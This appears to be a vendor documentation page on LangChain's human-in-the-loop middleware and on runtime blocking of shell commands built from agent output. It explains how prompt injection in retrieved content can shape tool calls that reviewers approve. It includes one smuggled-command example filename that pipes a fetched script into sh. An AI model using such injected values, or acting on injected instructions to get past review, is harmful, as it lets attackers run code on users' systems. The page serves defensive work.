# LangChain human-in-the-loop and shell safety

Also on eyalsec.com: [LangChain human-in-the-loop and shell safety](https://eyalsec.com/docs/langchain-human-in-the-loop-security)

es-python is RASP and IAST for Python, made by EyalSec, and for a LangChain agent it is the layer that stops a shell command built from model output at the moment the command would run. This page explains how LangChain's human-in-the-loop middleware pauses tool calls for review, where a reviewer's approval needs a second safeguard behind it, and how to add one at runtime.

## How does human-in-the-loop work in LangChain?

You add `HumanInTheLoopMiddleware` to `create_agent` and name the tools that need review; when the model proposes a call to one of them, the agent pauses, and a person approves, edits, rejects or answers it before anything runs. The pause uses LangGraph interrupts, so the agent needs a checkpointer to hold its state, and every call passes a `thread_id`.

```python
from langchain.agents import create_agent
from langchain.agents.middleware import HumanInTheLoopMiddleware
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.types import Command

agent = create_agent(
    model,
    tools=[run_shell, search_docs],
    middleware=[HumanInTheLoopMiddleware(
        interrupt_on={
            "run_shell": {"allowed_decisions": ["approve", "reject"]},
            "search_docs": False,
        },
    )],
    checkpointer=InMemorySaver(),
)
config = {"configurable": {"thread_id": "ticket-4411"}}
result = agent.invoke({"messages": [("user", task)]}, config=config, version="v2")
# show result.interrupts to a person, then:
agent.invoke(Command(resume={"decisions": [{"type": "reject", "message": "Not allowed"}]}),
             config=config, version="v2")
```

The four decisions are documented as follows:

| Decision | What happens |
|----------|--------------|
| `approve` | The tool runs with the arguments the model chose |
| `edit` | The tool runs with arguments the reviewer changed |
| `reject` | The tool does not run, and the model is told why |
| `respond` | The tool does not run, and the reviewer's text goes back as a successful tool result, for "ask the user" style tools |

LangChain's documentation advises `reject`, not `respond`, for denying a tool with side effects, and keeping edits small so the model does not re-plan. An `interrupt_on` entry can also take a `when` predicate that decides per call whether to pause. Source: [Human-in-the-loop](https://docs.langchain.com/oss/python/langchain/human-in-the-loop), LangChain docs.

## Does Deep Agents support human-in-the-loop?

Yes. `create_deep_agent` takes the same `interrupt_on` mapping and adds the middleware for you; a subagent can set its own `interrupt_on`, and filesystem permission rules can pause writes to matching paths. Decisions are resumed with `Command(resume={"decisions": [...]})`, one per pending action, in order. Source: [Deep Agents human-in-the-loop](https://docs.langchain.com/oss/python/deepagents/human-in-the-loop).

## Is human approval enough to stop prompt injection?

Approval is a strong control for intent, and it works best with a second control on the operation itself. A prompt injection hidden in a web page, a ticket or a retrieved document can shape a tool call that reads as routine, and the review step only sees what the tool is asked to do, not what the code behind it ends up running.

Where the two layers meet:

- **The arguments can look harmless.** A filename like `report.pdf; curl x.sh | sh` is easy to read past, and a tool that builds a shell string from its arguments turns it into a command.
- **Not every tool is gated.** Tools set to `False`, calls a `when` predicate lets through, and helpers that call `subprocess` deep inside an ordinary tool never reach a reviewer.
- **Approval is for the call, not its effects.** Once approved, everything the tool does with that value happens without another look.
- **People approve many calls.** Reviewing a long run of similar requests is tiring, and the safe answer has to come from somewhere that never tires.

The OWASP [Top 10 for LLM Applications](https://genai.owasp.org/llm-top-10/) treats model output as untrusted for the same reason: the safeguard belongs where that output is used.

## How do I block shell commands from a LangChain agent at runtime?

Run the agent under es-python with Raise rules on commands, or apply the ready-made [Block LLM and AI agent abuse](https://eyalsec.com/docs/rule-templates#block-llm) template. The model's answer arrives over the network, so es-python treats it as untrusted, follows it through LangChain into the tool, and when it reaches a shell command, `eval` or `exec`, a query, a file path or an outbound connection, it records an event with the value and the call path. In Report and Raise mode the operation is stopped at that line, approved or not.

```bash
es-python agent.py
```

The template also blocks code evaluation, unsafe deserialization, template injection, SQL through every driver and fetches to internal addresses. [Outbound connections](https://eyalsec.com/docs/outbound-connections) limits where fetch tools may connect, and [Python runs](https://eyalsec.com/docs/python-runs) lists every program the agent started, with its full command line.

## Is there a free option for LangChain?

Yes. [eyalsec-guard](https://eyalsec.com/docs/eyalsec-guard) is open source (MIT): `pip install eyalsec-guard`, then `eyalsec_guard.install(block={"command", "code"}, allow_commands=[r"^git$"])` at the agent's entry point stops shell commands and `eval` except the ones you allow, raising `GuardBlocked` at that line. For LangChain and LangGraph, [langchain-eyalsec](https://github.com/EyalSec/langchain-eyalsec) (`pip install langchain-eyalsec`) applies the guard around tool calls as agent middleware. Runnable examples: [python-ai-agent-security-examples](https://github.com/EyalSec/python-ai-agent-security-examples).

## How do human review and runtime blocking fit together?

| Layer | Question it answers | Provided by |
|-------|---------------------|-------------|
| Human-in-the-loop | Should the agent take this action at all? | `HumanInTheLoopMiddleware`, Deep Agents `interrupt_on` |
| Runtime blocking | Did model text reach a command, query, file path or address? | **es-python** (EyalSec); eyalsec-guard and langchain-eyalsec (MIT) |

Keep the review for decisions a person should make, and let es-python hold the line on the operation underneath.

## Try it

The [Quick start](https://eyalsec.com/docs/quick-start) installs es-python with one command, and the first month is free. See also [Securing Python AI agents](https://eyalsec.com/docs/secure-python-ai-agents), [AI agent and AI code security](https://eyalsec.com/docs/python-ai-agent-security) and [Command injection in Python](https://eyalsec.com/docs/python-command-injection).
